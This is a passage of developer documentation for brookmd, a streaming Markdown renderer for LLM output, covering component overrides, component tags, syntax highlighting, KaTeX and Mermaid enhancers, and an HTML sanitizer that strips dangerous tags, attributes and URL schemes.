> `inlineComponentTags` chip, or a `componentTags` tag that lands inside a list
> item or blockquote (where it is a real *nested* Component block, rendered as an
> element inside its container's HTML), takes the element path. So an override
> that reads `props.block.…` throws `can't access property "kind", block is
> undefined` for those occurrences — intermittently, because it depends on where
> the model happened to put the tag.
>
> Write any override for a name that can appear in both positions defensively:
>
> ```tsx
> const Thinking = ({ block, children }) =>
>   block ? <Panel data={block.kind.data}>{children}</Panel> : <span>{children}</span>;
> ```
>
> Three things make this survivable rather than fatal: block-kind keys are typed
> to `BlockComponentProps`, so a mismatched override is a **compile** error; a raw
> element whose name collides with a block-kind key (`<Table>`, `<Alert>`… — only
> reachable with raw-HTML passthrough on) is never dispatched to that override;
> and every block renders inside its own **error boundary**, so a throwing
> override costs that one block instead of unmounting the document. Wire
> [`onBlockError`](#onblockerror) to see them.

Rules worth knowing:

- **There is no `node` prop / no syntax tree.** Introspect via `className` /
  `data-*`, or — better — opt into the typed **[structured-data
  channel](#structured-block-data-setblockdata)** (`blockData: true`) and read
  `block.kind.data` (and the typed `props.table` / `heading` / `code` / `math` /
  `list` fields) directly — no HTML re-parsing.
- **Overrides apply to the OPEN (streaming) block too**, not just settled ones —
  so a design-system renderer (Tailwind classes on `p`/`ul`/`li`, inline
  `<a>`/`<code>` overrides) stays styled mid-stream. The tail's HTML is always
  well-formed (the parser speculatively closes it). If a `sanitize` is supplied
  it runs first, on every block.
- **No `components` prop ⇒ the original fast path** (`innerHTML`, byte-identical
  output). The HTML→React conversion runs only when you actually supply
  overrides, and is memoized per `(block id, html)` so committed blocks don't
  re-parse as the stream grows.
- For **code blocks** the built-in highlighter is the default; it is bypassed
  (so your override wins) when you pass `components.CodeBlock`, `components.pre`,
  or `components.code`.

#### Inline text decorators

Wrap or replace matched inline **text** while streaming — e.g. bold financial
figures — without writing your own HTML re-parser. A `decorators` entry runs
POST-parse on real inline **text nodes only** (never URLs, code, or markup), once
per committed block, so a long document stays **O(n)**.

```tsx
import { BrookMarkdown, wrapLink } from "brookmd";

// HOIST it (module scope) or memoize — a fresh identity each render busts the
// per-block memo and re-decorates every block on every patch (a dev warning fires).
const decorators = [
  { match: /\$[\d.]+[BMK]|FY\d{4}|\d+(?:[-–]\d+)?%/g, replace: (t) => <mark>{t}</mark> },
  // Linkify a ticker — route the href through the safe helper (see below):
  { match: /\$[A-Z]{1,5}\b/g, replace: (t) => wrapLink(t, { href: `/sym/${t.slice(1)}` }) },
];

<BrookMarkdown client={client} decorators={decorators} />;
```

- **Trusted surface — not sanitized.** A decorator's `replace` output is spliced
  straight into the tree and does **not** pass through brookmd's attribute sanitizer
  (React renders a `javascript:` href without complaint). Treat `decorators`
  exactly like `components`: build only trusted nodes, and route any link href
  through `wrapLink` or the exported `safeUrl`.
- **`skipInside`** defaults to `['a','code','pre','kbd','math']`; override per decorator.
  `math` stands for any element of class `math`: its text is TeX, and a changed formula
  would be typeset and copied as changed.
- **Per-text-node.** A value split by inline markup (e.g. `$2.<em>5</em>B`) is two
  text nodes and won't match across them — match against settled, contiguous text.
- Matching is pure and stateless, so a value streamed char-by-char decorates
  **identically** to a one-shot render. Same API on `brookmd/dom`
  (`mountBrookMarkdown(client, el, { decorators })`); a decorator there returns a
  `Node` or string.

`urlTransform?: (url, { tag, attr }) => string` rewrites `href`/`src`/`poster`
URLs, and `srcset`, `background`, `ping` and `attributionsrc` ones as `attr: "src"`, as
blocks render (proxy images, add UTM params). It also covers the `children` and `attrs` a
component override receives, but not its raw `html` string. Its output is re-sanitized
(`safeUrl(urlTransform(safeUrl(value)))`), so a buggy transform can never emit a
`javascript:` / `data:text/html` URL. Hoist/memoize it for the same reason as
`decorators`.

<a id="math-with-katex"></a><a id="mermaid-diagrams"></a>

#### Math, diagrams and table buttons — `brookmd/enhance`

brookmd marks up math and diagrams and leaves the drawing to KaTeX and Mermaid, which you
install yourself. `brookmd/enhance` runs them over the rendered blocks, each block once,
after it closes. One wrapper covers a whole thread, including messages added later:

<!-- typechecked -->
```tsx
import type { ReactNode } from "react";
import katex from "katex";
import "katex/dist/katex.min.css";
import { katexEnhancer, mermaidEnhancer, tableToolbar } from "brookmd/enhance";
import { Enhance } from "brookmd/enhance/react";

// Outside the component: new enhancers redo all the work.
const enhancers = [
  katexEnhancer(katex),                       // needs `gfmMath`
  mermaidEnhancer(() => import("mermaid")),   // Mermaid 10 or later, loaded for the first diagram
  tableToolbar(),                             // copy and download buttons: CSV and Markdown
];

export function Thread({ children }: { children: ReactNode }) {
  return <Enhance with={enhancers}>{children}</Enhance>;
}
```

Without React, call `enhance(element, enhancers)`. It returns a function that stops and
restores the original DOM.

- **`katexEnhancer(katex, { options?, onError? })`** — copying a selection gives the LaTeX
  source. The defaults are strict because a model writes the formulas (`trust: false`, size
  and expansion limits). A formula that could freeze the page, or that defines a macro with
  parameters, stays as source and goes to `onError`.
- **`mermaidEnhancer(mermaid, { config?, onError? })`** — runs with
  `securityLevel: "strict"`. **Links and images inside a diagram do not go through
  `urlTransform`**, so a [URL policy](#images-and-links-can-leak-data--createurlpolicy)
  does not cover them.
- **`tableToolbar({ formats?, copy?, download?, fileName?, labels?, csvFormulaGuard?, onCopy?, onError? })`**
  — top-level tables only. Cells that a spreadsheet would run as a formula get a leading
  `'`. `tableToRows`, `toCsv`, `toTsv` and `toMarkdownTable` are exported for a button of your
  own.
- Math in a long list appears when the list closes, and an inline formula does not break
  across lines.
- Only content inside a block wrapper is enhanced. `BrookMarkdownStatic` output has one. For
  `renderToString` output, or a component that replaces a whole block, add it:
  `className={"brook-block" + (open ? " brook-open" : "")}`.
- Write your own with `{ name, selector, apply(element, ctx) }`, the `Enhancer` type.

##### Code buttons — `codeToolbar`

*(since 0.32.0)* Buttons in the header of every code block, or below a fence that has no
header (in a list or a quote). Copy and Download are on; the rest you ask for:

<!-- typechecked -->
```ts
import { codeToolbar } from "brookmd/enhance";

const enhancers = [
  codeToolbar({
    wrap: true,          // a button that wraps long lines; `wrapped: true` starts that way
    maxHeight: 400,      // px: taller code scrolls, and gets an Expand button
    lineNumbers: true,   // never part of a copy or a selection
    fileName: "answer",  // answer.ts, answer.py, …; or (info) => string
    labels: { copy: "Kopieren", copied: "Kopiert", download: "Herunterladen" },
  }),
];
```

- There is one Copy button: this one takes the place of the renderer's own, so `labels` and
  `onCopy` apply to it. `copy: false` keeps the renderer's.
- Buttons appear when the block has closed. Diagrams (`mermaid` fences) get none.
- The file extension comes from a fixed list; an unknown language, and a Windows batch
  file, is saved as `.txt`. The file name is made safe, so it may come from the message.
- Line numbers need `brookmd/styles.css`. They are drawn from the `data-brook-lines`
  attribute of the `<code>`, if you write your own CSS.
- Other options: `download`, `onCopy({ text, language, element })`, `onError`. Further
  labels: `toolbar`, `wrap`, `expand`, `collapse`.

Prefer to draw math or diagrams in a component? `components.MathBlock` receives the LaTeX of display
math as `props.text`. Skip it while `props.open` is true: a half-typed formula or diagram
does not parse.

#### Bring your own highlighter

`components.CodeBlock` (or `components.pre` / `components.code`) bypasses the
built-in highlighter entirely. If yours is async, render plain while the fence is
open and highlight once on close — never per patch:

```tsx
import { useEffect, useState } from "react";
import type { BlockComponentProps, Components } from "brookmd";
import { highlightToHtml } from "./my-highlighter"; // (code, lang) => Promise<string>

const components: Components = {
  CodeBlock: ({ text = "", language, open }: BlockComponentProps) => {
    const [html, setHtml] = useState<string | null>(null);
    useEffect(() => {
      if (open) return;
      let live = true;
      highlightToHtml(text, language || "text").then((h) => { if (live) setHtml(h); });
      return () => { live = false; };
    }, [open, text, language]);
    if (open || html === null) return <pre><code>{text}</code></pre>;
    return <pre dangerouslySetInnerHTML={{ __html: html }} />;
  },
};
```

An override gives up the incremental streaming highlighter (the fence stays plain
until it closes). If all you need is one more language, keep the fast path and
register it instead — see [`registerLanguage`](#highlightcode-lang).

#### Interactive task lists

GFM task-list checkboxes are emitted `disabled` (`<input checked="" disabled=""
type="checkbox">`) because that is GFM's byte-exact output. Override the `input`
tag to make them live. React reads the tick as `defaultChecked`:

```tsx
import type { Components } from "brookmd";

const components: Components = {
  input: (p: { type?: string; defaultChecked?: boolean }) =>
    p.type === "checkbox" ? (
      <input type="checkbox" checked={!!p.defaultChecked} onChange={onToggle} />
    ) : (
      <input {...p} />
    ),
};
```

The rendered markup is a **view** of the markdown: to persist a toggle, flip
`[ ]` ⇄ `[x]` in your source string and re-feed it with `setContent`. With
`blockData: true`, a `List` block's `props.list.items[i].start` is the
document-absolute offset of that item's marker, which is enough to locate the
checkbox to rewrite (nested items carry no offset).

The props include `disabled`. An override that spreads them has to undo it:
`<input {...p} disabled={false} onChange={onToggle} />`.

#### Lazy images

```tsx
const components = { img: (p: any) => <img loading="lazy" decoding="async" {...p} /> };
```

Pair it with `urlTransform` if you also proxy or resize remote image URLs.

### Structured block data (`setBlockData`)

Set `blockData: true` in the per-stream config and each block carries typed
structured data on `block.kind.data`, also surfaced as typed fields on the
component props — so you build toolbars, tables of contents, charts, copy
buttons, etc. from **data**, never by re-parsing the rendered HTML or walking
a syntax tree. Off by default; when off, output and CommonMark/GFM conformance are
byte-identical, so non-users pay nothing.

| Kind | `block.kind.data` | prop | use |
|------|-------------------|------|-----|
| `Table` | `{ headers, rows, aligns }`, cells `{ text, html }` | `props.table` | sort / filter / transpose / CSV / chart |
| `Heading` | `{ level, text, id }` | `props.heading` | table of contents with anchors |
| `CodeBlock` | `{ lang, meta?, code }` | `props.code` | decoded source (copy / run) |
| `MathBlock` | `{ latex }` | `props.math` | LaTeX source (re-render) |
| `List` | `{ ordered, start?, items? }`, items `{ html, start? }` | `props.list` | ordered-list numbering; `items[i].start` is the document-absolute offset of that top-level item's marker (absent for nested items) |
| `Blockquote` / `Alert` | `{ nested }` (Alert also `{ kind }`), each `{ html }` | `props.container` | render inner sub-blocks KEYED, so a streaming quote re-renders only its open last child |

Each cell's `text` is inline-stripped plaintext (for sort/filter/CSV/logic);
`html` is the inline-rendered display HTML. The data **streams** with the
document — a growing table or a heading carries its structured data on every
patch, in lock-step with the HTML — something a batch HTML-AST cannot do.

```tsx
// Table of contents from heading data — no DOM, works mid-stream:
const toc = client.getSnapshot()
  .filter((b) => b.kind.type === "Heading" && b.kind.data)
  .map((b) => b.kind.data as { level: number; text: string; id: string });
```

For copy and download buttons on tables, use
[`tableToolbar`](#math-diagrams-and-table-buttons--brookmdenhance); it needs no `blockData`.
`props.table` is for tables you draw yourself. The override runs on open blocks too, so
`rows` grows as they arrive: keep only the UI state (sort, filter) in React and derive the
rows, and fall back to `html` while `table` is undefined. Compute on each cell's `text`;
display its `html`.

### Component tags

LLMs increasingly emit custom component tags like `<Thinking>…</Thinking>`. By
default these are inert (escaped, or — with `unsafeHtml` — raw HTML whose body
is *not* markdown). Opt in by allowlisting the tag names:

```tsx
const client = new BrookClient({ config: { componentTags: ["Thinking", "Callout"] } });
```

Now a listed tag is a **markdown container**: its inner content is parsed as
markdown, it spans blank lines up to its matching close tag (not split like a
raw HTML block), it nests, and a `</Tag>` inside a code fence stays content. It's
**safe without `unsafeHtml`** — the tag is allowlisted and its attributes are
sanitized (event handlers dropped, dangerous URL schemes → `#`).

Where a block tag may open and close:

- `<think>` opens a block at the start of a line, with or without text after it.
- `</think>` closes it at the start of a line, and any text after it (`</think>Answer`) is a
  paragraph outside the block. After text it closes only at the end of the line; in the
  middle of a sentence, a code span or a fence it is content.
- `<think>a</think>` alone on a line is a block. `<think>a</think> and more` is a sentence
  with an unknown tag in it, not a block.
- A tag that is also in `inlineComponentTags` opens a block only when it is alone on its line.
- Tags nest up to 16 deep. Beyond that an opening tag is text.

Each renders as a `Component` block. Override it in React by tag name (or with
the generic `Component` fallback). The override receives `tag`, the sanitized
`attrs`, the inner content as ready-to-render **`children`** (the easy path), and
also `html` (the inner already-rendered markdown string, for
`dangerouslySetInnerHTML`):

```tsx
<BrookMarkdown
  client={client}
  components={{
    Thinking: ({ children }) => (
      <details className="thinking">
        <summary>Reasoning</summary>
        {children}
      </details>
    ),
  }}
/>
```

> **`children` vs `html`.** A `Component` override that renders *neither* shows
> **empty** (a common first-try gotcha). Prefer **`children`** — a parsed React
> tree with nested overrides applied; reach for `dangerouslySetInnerHTML={{ __html:
> html }}` only when you need the raw string. `attrs` keys are React-form
> (`class`→`className`, `for`→`htmlFor`) so `{...attrs}` spreads cleanly. While
> streaming, both reflect the partial inner content and re-render as more arrives.
> With no override the block renders as `<thinking …>…</thinking>`. Tag names
> match case-sensitively; off unless `componentTags` is set.

<a id="inline-component-tags"></a>

#### Inline component tags

`componentTags` handles **block** containers (a `<Thinking>` at the start of a line). For
**inline** custom elements — ticker chips, citations, `@mentions`, inline tooltips
that sit *inside* a paragraph, heading, list item, or **table cell** — use
`inlineComponentTags`:

```tsx
const client = new BrookClient({ config: { inlineComponentTags: ["tik"] } });

<BrookMarkdown
  client={client}
  components={{
    tik: ({ symbol, children }) => <span className="ticker">{children ?? symbol}</span>,
  }}
/>;
```

Now `Apple <tik symbol="AAPL">AAPL</tik> rose 2%` (or self-closing
`<tik symbol="AAPL"/>`) dispatches the inline `<tik>` to `components.tik`: its
inner is parsed as **inline markdown** (the `children`), its attributes become
props, and it's **safe without `unsafeHtml`** (attributes sanitized, allowlisted
tags only). It works everywhere inline content does — **including table cells**.
Tag names match **case-sensitively** and dispatch verbatim to `components[tag]`
(`<tik>`→`components.tik`, `<Cite>`→`components.Cite`). The
two lists are independent: list a tag under `componentTags` for blocks,
`inlineComponentTags` for inline, or both for both.

Where an allowlisted tag actually lands:

| Position | Result |
| --- | --- |
| Start of a line, top level | block `Component` — override gets `BlockComponentProps` |
| Own line inside a list item / blockquote | real **nested** Component block, emitted as an element inside the container's HTML — the override is dispatched by **element name**, so it gets attributes + `children` and **no `block`** |
| Mid-paragraph, listed in `inlineComponentTags` | inline element — attributes + `children`, no `block` |
| Mid-paragraph, NOT listed in `inlineComponentTags` | escaped text |
| Inside a table cell | escaped text (cells are inline-only) |

An allowlisted tag in a position that is not supported degrades **inertly**
(escaped) — it never consumes surrounding content. But note rows 2 and 3: those
DO render, through the element path, which is why an override that reads
`props.block` must guard for its absence (see [the two prop
contracts](#custom-components--overrides)).

> **Link-bridge alternative.** Before `inlineComponentTags`, the way to get an
> inline custom element was the link bridge: emit `[$AAPL](tik://AAPL)` and
> override `a` to render a chip when the href scheme matches. It's XSS-safe and
> renders inline-in-cells too — `inlineComponentTags` simply replaces that
> workaround with first-class inline elements.

### Safe raw HTML

LLMs emit a little raw HTML — `<br>`, `<sub>`/`<sup>`, `<mark>`, and HTML comments
as markers (`<!--mk:id-->`). `unsafeHtml` is all-or-nothing; instead opt into a
**sanitizer** that renders a safe subset natively. Setting `htmlAllowlist` and/or
`dropHtmlTags` (even to `[]`) engages it:

```ts
// Render only these inline tags; escape everything else:
new BrookClient({ config: { htmlAllowlist: ["br", "sub", "sup", "mark"] } });

// Or allow everything except a built-in dangerous set:
new BrookClient({ config: { htmlAllowlist: [] } });
```

- **HTML comments are dropped** — no more `<!--mk:id-->` surfacing as escaped text
  — in every mode except bare `unsafeHtml` pass-through.
- **`htmlAllowlist: ["br", …]`** renders only those inline tags; everything else is
  escaped. **`htmlAllowlist: []`** (empty) allows *all* tags **except a built-in
  dangerous set** (`script`, `style`, `iframe`, `object`, `embed`, `form`, `svg`,
  `xmp`, `plaintext`, … — **non-overridable**: allowlisting one still drops it).
- **`dropHtmlTags: ["mk", …]`** removes those tags entirely (markup gone; inner
  text stays as inert text).
- Every rendered tag's **attributes are sanitized**: `on*` handlers and `style`
  (a CSS beacon / clickjacking vector) are dropped, and dangerous URL schemes
  (`javascript:`, …, including multi-encoded) become `#` — in `href`, `src`,
  `srcset`, `poster`, `cite`, `action`, `data`, `longdesc` and `background`.
- A further set of **DOM-hazard attributes is dropped outright** (case-insensitive)
  — they neither execute nor carry a URL, but each lets authored markup reach
  past the text it should be:
  `srcdoc` (inline document injection), `is` (customized-built-in upgrade),
  `autofocus` / `contenteditable` (focus-steal, UI spoof), `id` / `name` (DOM
  clobbering — an element shadowing `document.getElementById` or a global),
  `slot` / `part` / `exportparts` (shadow-DOM injection), `form`, `formaction`,
  `formenctype`, `formmethod`, `formnovalidate`, `formtarget` (form hijack),
  `xmlns` / `xlink:*` (namespace escape hatch), and `ping` / `attributionsrc` (tracking
  beacons).
  Some are inert *today* only because the tag that gives them meaning is already
  in the dangerous set — they are dropped anyway so the policy never depends on
  that coincidence. `class`, `title`, `alt`, `target`, `rel`, `data-*` and
  `aria-*` are unaffected.
- **`class` is a risk if your app ships utility CSS** such as Tailwind: no script runs, but
  `<sup class="fixed inset-0 z-50">` covers the page. For model or user text set
  `htmlAttributes: false`, and allowed tags render without any attribute. `chatDefaults`
  does. If you add a tag that needs one to the preset's list, such as `<a href>` or
  `<details open>`, set `htmlAttributes: true` too.
- **This applies to raw HTML only.** [Component tags](#component-tags) stay
  permissive: their attributes become framework *props* on `components[tag]`, so
  `<Tab id="x">` keeps `id` — the consumer's component decides whether it ever
  reaches the DOM. `on*`, `style` and dangerous URL schemes are filtered there too.
- **Scope:** *inline* raw HTML by default. Block-level raw HTML stays escaped
  unless you also set `blockHtml` (below). Tag matching is case-insensitive.

#### Block-level raw HTML (`blockHtml`)

A model that emits a disclosure widget on its own lines —

```html
<details>
<summary>Sources</summary>
Three filings and a transcript.
</details>
```

— produces an *HTML block*, not inline HTML, so the sanitizer above leaves it
escaped. Opt in with `blockHtml` and it renders as real elements:

```ts
new BrookClient({ config: { htmlAllowlist: [], blockHtml: true } });
// or restrict it:
new BrookClient({ config: { htmlAllowlist: ["details", "summary"], blockHtml: true } });
```

- **Only meaningful with the sanitizer engaged.** `blockHtml` on its own does
  nothing; it extends `htmlAllowlist` / `dropHtmlTags` to block level. Default
  `false`, so existing sanitizer users keep escaped block HTML until they opt in.
- **Same policy, no exceptions.** Tags go through the same allow / drop /
  non-overridable-dangerous decision and the same hardened attribute policy as
  inline raw HTML — a block-level `<div onclick=… id=… srcdoc=…>` renders as a
  bare `<div>`.
- **Scope: CommonMark HTML block types 6 and 7** — a known block-level tag
  (`<details>`, `<div>`, `<table>`, `<section>`, …) or any other complete tag
  alone on its line. **Types 1–5 stay escaped/dropped**, as with the flag off:
  type 1 is the raw-text family (`<script>`, `<pre>`, `<style>`, `<textarea>`),
  where a browser reads everything after the opening tag as unparsed text — so a
  *speculative* close mid-stream is an mXSS vector — and types 2–5 (comments,
  processing instructions, CDATA, declarations) carry no renderable element at
  all. A block `<script>` is escaped in every configuration, including with
  `script` explicitly allowlisted and `unsafeHtml` also on.
- **Streaming: speculative closers.** While the block is still arriving, every
  still-open element gets a closer appended, so the HTML you have received *so
  far* is always a complete tree — `<div>\n<b>bol` renders as
  `<div><b>bol</b></div>`, and the closers simply stop being speculative when the
  author's own `</b></div>` lands (the emitted bytes don't change). A half-arrived
  tag (`<spa`, `<a href="htt`) renders as **nothing** until it completes, the same
  pending-invisible contract as a streaming markdown link's URL; if the stream
  ends on one, it settles as escaped text. Mis-nesting is repaired rather than
  propagated: `<b><i></b>` emits `<b><i></i></b>`, and a close tag matching
  nothing open is dropped. A type-6/7 block ends at a blank line even with tags
  open — the closers land there.
- **Markdown inside the HTML is not parsed** (the body is text + tags).
  Re-entering markdown inside a raw block is a later stage.

### Types

```ts
interface Block {
  id: number;
  kind: { type: "Paragraph" | "Heading" | "CodeBlock" | "List" | ...; data?: unknown };
  html: string;        // safe to inject via dangerouslySetInnerHTML
  open: boolean;       // still being built (last block in active tail)
  speculative: boolean; // closed by inference, may be revised
  start: number;       // byte range in the source. Not always whole lines: text after a
  end: number;         // closing `$$` or component tag is a block that starts mid-line
}

type BlockKindTag =
  | "Paragraph" | "Heading" | "CodeBlock" | "MathBlock" | "Mermaid" | "List"
  | "Blockquote" | "Alert" | "Table" | "Rule" | "Html" | "Component";

// Override map for <BrookMarkdown components={...} />. Block-kind keys are typed
// to BlockComponentProps; every other key is an ELEMENT override and receives
// that element's attributes + children — no `block`. (See "two prop contracts".)
type Components = {
  [K in BlockKindTag]?: React.ComponentType<BlockComponentProps> | string;
} & {
  [tag: string]: React.ComponentType<any> | string | undefined;
};

// Props a block-kind override receives (e.g. components.CodeBlock)
interface BlockComponentProps {
  block: Block;
  html: string;        // this block's rendered HTML (for `Component`: the INNER html)
  children?: unknown;  // React only: that inner content already parsed to a node tree
  open: boolean;
  speculative: boolean;
  text?: string;       // decoded source — CodeBlock / MathBlock
  language?: string;   // info string, first word — CodeBlock
  meta?: string;       // info string, the rest (`title="src/main.ts"`) — CodeBlock
  tag?: string;        // component-tag name — Component
  attrs?: Record<string, string>; // sanitized attrs, React name-form — Component
  // Typed structured data — present only with `blockData: true`:
  table?: TableData;          // { headers, rows, aligns }, cells { text, html }
  heading?: HeadingData;      // { level, text, id }
  code?: CodeBlockData;       // { lang, meta?, code }
  math?: MathBlockData;       // { latex }
  list?: ListData;            // { ordered, start?, items? }
  container?: ContainerData;  // { nested } — Blockquote / Alert
}
```

`htmlToReact(html, components)` and `parseTrustedHtml(html)` are also exported
for advanced use (e.g. rendering a single block's HTML to a React tree yourself).
Every type above also lives in the value-free `brookmd/types` entry — see [all
entry points](#all-entry-points).

### `highlight(code, lang)`

Optional. A tiny native-RegExp tokenizer that emits `<span class="t-…">` spans
(coloured by `brookmd/styles.css`, or by your own rules for those classes). The
language name is matched case-insensitively; an unknown language — or a block over
50 000 characters — falls through to plain escaped text.

```ts
import { highlight, supportedLangs } from "brookmd/highlight";
const html = highlight("const x = 1;", "ts");
supportedLangs(); // every info-string name currently registered
```

| Language | Info-string names |
|---|---|
| JavaScript / TypeScript | `js`, `javascript`, `jsx`, `ts`, `typescript`, `tsx` |
| Rust | `rust`, `rs` |
| Python | `python`, `py` |
| Go | `go` |
| Shell | `bash`, `sh`, `shell` |
| JSON / SQL | `json`, `sql` |
| HTML / XML / CSS | `html`, `xml`, `css` |
| *(since 0.30.0)* YAML, TOML, diff, Java, C, C++, C#, PHP, Ruby, Swift, Kotlin, Dockerfile | `yaml`, `yml`, `toml`, `diff`, `java`, `c`, `cpp`, `c++`, `cs`, `csharp`, `php`, `rb`, `ruby`, `swift`, `kt`, `kotlin`, `dockerfile` |

#### Adding a language — `registerLanguage` *(since 0.30.0)*

Register your own and it joins the **incremental streaming** highlighter — a
`components.CodeBlock` override would replace that machinery, this extends it:

```ts
import { registerLanguage } from "brookmd/highlight";

registerLanguage(["ini", "conf"], {
  // Tried in order at the cursor; every regex MUST be sticky (`/…/y`).
  pats: [
    ["com", /[#;][^\n]*/y],
    ["sel", /\[[^\]\n]*\]/y],
    ["attr", /[A-Za-z_][\w.-]*(?=\s*=)/y],
    ["str", /"(?:[^"\\]|\\.)*"/y],
    ["num", /-?\d+(?:\.\d+)?/y],
    ["pun", /[=,]/y],
    ["ws", /\s+/y],       // catch-all: unmatched characters emit as plain text
  ],
  kw: ["true", "false", "null"],
});
```

```ts
registerLanguage(names: string | string[], def: {
  pats: Array<[token: string, re: RegExp]>;
  kw?: Iterable<string>;
  lineSafe?: boolean;
}): void
```

- **Token names** are the classes the theme already colours: `kw`, `str`, `rx`,
  `num`, `lt`, `com`, `fn`, `ty`, `mac`, `dec`, `attr`, `sel`, `tag`, `var`,
  `pun`, `txt`, plus `ws` (emitted verbatim, no span).
- **`ident` is the keyword hook.** A pattern classed `ident` (e.g.
  `["ident", /[A-Za-z_$][\w$]*/y]`) resolves per match: a name in `kw` becomes
  `kw`, a name followed by `(` becomes `fn`, a Capitalized name becomes `ty`, and
  anything else is emitted as plain text. `kw` on its own does nothing without an
  `ident` pattern.
- Registering an existing name **replaces** it, built-ins included. Names are
  lowercased; register at module scope, before the first fence renders.

A streaming block in a registered language is re-highlighted as it grows, and shows
plain text past 8 KB until it closes. If a finished line of your language keeps its
colours whatever follows, add `lineSafe: true` to stream it like a built-in one; the
option's doc comment lists what that requires.

#### More languages: `brookmd/languages`

Ready-made tables, all `lineSafe`. Importing registers nothing, and a bundler keeps
only the ones you use (all of them add about 3.5 kB gzipped to the highlighter).

```ts
import { registerAllLanguages } from "brookmd/languages";
registerAllLanguages(); // once, before the first render; keeps any name already registered

// or pick
import { registerLanguage } from "brookmd/highlight";
import { hcl, lua } from "brookmd/languages";
registerLanguage("lua", lua);
registerLanguage(["hcl", "tf"], hcl);
```

Exports: `dart`, `elixir`, `graphql`, `haskell`, `hcl`, `ini`, `lua`, `makefile`,
`nix`, `perl`, `powershell`, `protobuf`, `r`, `scala`, `scss`, `svelte`, `vue`, `zig`.
`vue` and `svelte` are coloured as markup, without script or style rules.

### Streaming syntax highlighting

A code fence is highlighted **while it streams**, not only once it closes. On by
default; turn it off with `streamingHighlight={false}` (React) or
`{ streamingHighlight: false }` (the DOM mount options / Vue / Svelte / Solid),
which restores the plain-until-close behaviour.

It stays O(n) over the whole block rather than re-highlighting the fence on every
chunk. An open block keeps a **frozen prefix** — markup for everything behind a
checkpoint, which later bytes provably cannot rewrite — and re-tokenizes only the
**tail** after it, about one source line's worth per patch. When the fence closes,
the tokenizer resumes from that checkpoint instead of starting over, so a block
that streamed in highlights near-instantly.

Two things worth knowing:

- **The tail is speculative.** A prefix of source does not tokenize like the same
  prefix of a longer source: `const s = "hello` is a stray quote plus an
  identifier until its closing quote lands, and `123.456e` is `123` plus loose
  fragments until a digit arrives. So the last line's colours can shift as bytes
  come in. Nothing behind the checkpoint ever changes.
- **The settled markup is byte-identical** to `highlight(text, lang)` either way.
  Turning this on or off changes when colour appears, never what it is.

#### Where the colour front sits: `"wavefront"` (default) vs `"eager"`

`streamingHighlight` takes `boolean | "wavefront" | "eager"`; `true` means
`"wavefront"`.

|                 | frozen prefix | speculative tail                            |
| --------------- | ------------- | ------------------------------------------- |
| `"wavefront"`   | coloured      | plain text until its line completes          |
| `"eager"`       | coloured      | coloured, rebuilt every patch                |
| `false`         | plain         | plain (whole fence stays plain until close)  |

The default paints the tail as a **single text node** and updates its character
data per patch. Colour therefore follows a wavefront one checkpoint — in practice
one source line — behind the stream head, and at an LLM's token rate that is a
sub-second lag on one line.

That is a deliberate trade, and the tail is the right place to make it. The tail's
colours are *already* provisional by contract (see above): they may change on the
next byte, so they are the least trustworthy pixels on screen. What they cost is
not: highlighting them means building a span-dense subtree, throwing it away, and
building it again on every frame. Measured in a real browser on a streamed 32 KB
fence, that was **~758 ms** of extra work over the same fence with highlighting
off — and ~96% of it was style/layout/paint, not script. The final DOM is
identical either way (same 5,748 nodes); it was pure churn. Painting the tail as
text removes essentially all of it: element creations under the open `<code>` drop
from 7.5× the settled block's spans to 2.25× (i.e. the two unavoidable passes),
and trips through the HTML parser from ~1 per patch to ~0.13.

Pass `"eager"` to put the colour back on the tail per patch — worth it for short
fences, or when the fence is the whole point of the page and the cost is
acceptable. Nothing else changes: every mode streams the same TEXT at every patch
and settles to byte-identical markup.

Blocks past the highlighter's 50 000-character guard, unknown languages, and any
fence taken over by a `components.CodeBlock` / `pre` / `code` override are
unaffected — they behave exactly as before.

## Coverage

**CommonMark 0.31: 100% (652/652 spec examples), byte-exact** — every section,
including the hard ones (nested/loose lists, link reference definitions, link
precedence, lazy blockquote continuation). Plus GFM extensions, also **24/24
byte-exact**: tables, strikethrough, task lists, extended autolinks, GitHub
alerts (`> [!NOTE]` → styled callouts), footnotes (`[^1]` + `[^1]:`), and math
(`$…$`, `$$…$$`, `\(…\)`, `\[…\]`). Autolinks and alerts are on by default;
footnotes and math are opt-in per stream (see
[Per-stream config](#per-stream-config)).

*Byte-exact* means the full output string matches the reference renderer's
byte-for-byte — not a structurally normalized or whitespace-forgiving compare.
Both counts are the harnesses' **default** floors (`CMARK_MIN_EXACT=652`,
`GFM_MIN_EXACT=24`, pinned explicitly in the CI workflows), so a single byte of
regression fails the build even when the normalized tally stays green.

The only deviations from the reference output are deliberate brookmd choices,
folded by a documented `canonicalize` step applied to **both** sides before
comparison — the only transform on the byte-exact path, so it can erase our
intentional extras but never hide a structural divergence:

| Deliberate difference | Reference emits |
|---|---|
| `target="_blank" rel="noopener noreferrer nofollow"` on links (security-only) | no such attrs |
| `data-lang="…"` on code blocks (alongside `class="language-…"`) | `class` only |
| HTML5 void elements (`<br>`) | XHTML self-closing (`<br />`) |
| `style="text-align:…"` on table cells | GFM's deprecated `align="…"` |

See `crates/brookmd-core/tests/{cmark_spec,gfm_spec,footnotes,math}.rs` for the
runners, the `canonicalize` source, and the floors.

GitHub alerts render to GitHub-compatible markup
(`<div class="markdown-alert markdown-alert-note">…`), so existing markdown CSS
styles them, and they're overridable as a block kind via `components.Alert`.

## What it doesn't do

By design, not yet, or only partially:

- **Raw HTML in markdown** — escaped by default, not passed through. (Security
  default. The `unsafeHtml: true` config flag disables the escape but must never
  be enabled for untrusted input without a `sanitize` hook.)
- **Forward link references when streaming** — a `[ref]` used *before* its later
  `[ref]: url` definition can't resolve until the definition arrives; one-shot
  parsing handles it fully. While streaming, a block that has already closed is not
  revised, so there the reference stays as literal text. A block that closes in the same
  chunk as a half-received definition waits for the end of that line. A title on a line
  of its own can still come too late.
- **Definition lists** — out of scope for v1.
- **KaTeX and Mermaid** — not included. You install them, and
  [`brookmd/enhance`](#math-diagrams-and-table-buttons--brookmdenhance) runs them.
- **Plugins** — there is no plugin API for new syntax. Component tags, decorators and
  `components` are the extension points.

## Performance

Every realistic streaming shape (long paragraph, fenced code block, GFM table,
blockquote/alert, flat list, math fence, reference-heavy document) parses in
**O(n) total work**, not O(n²) — at every chunk size from 16 bytes (char-by-char)
up. Each shape has an incremental cache that mirrors the structure of the block
so that an append only does work proportional to the *newly arrived* bytes, not
the growing tail. See [CHANGELOG.md](./CHANGELOG.md) for per-shape numbers and
the regression that prompted each cache; the canonical bench is
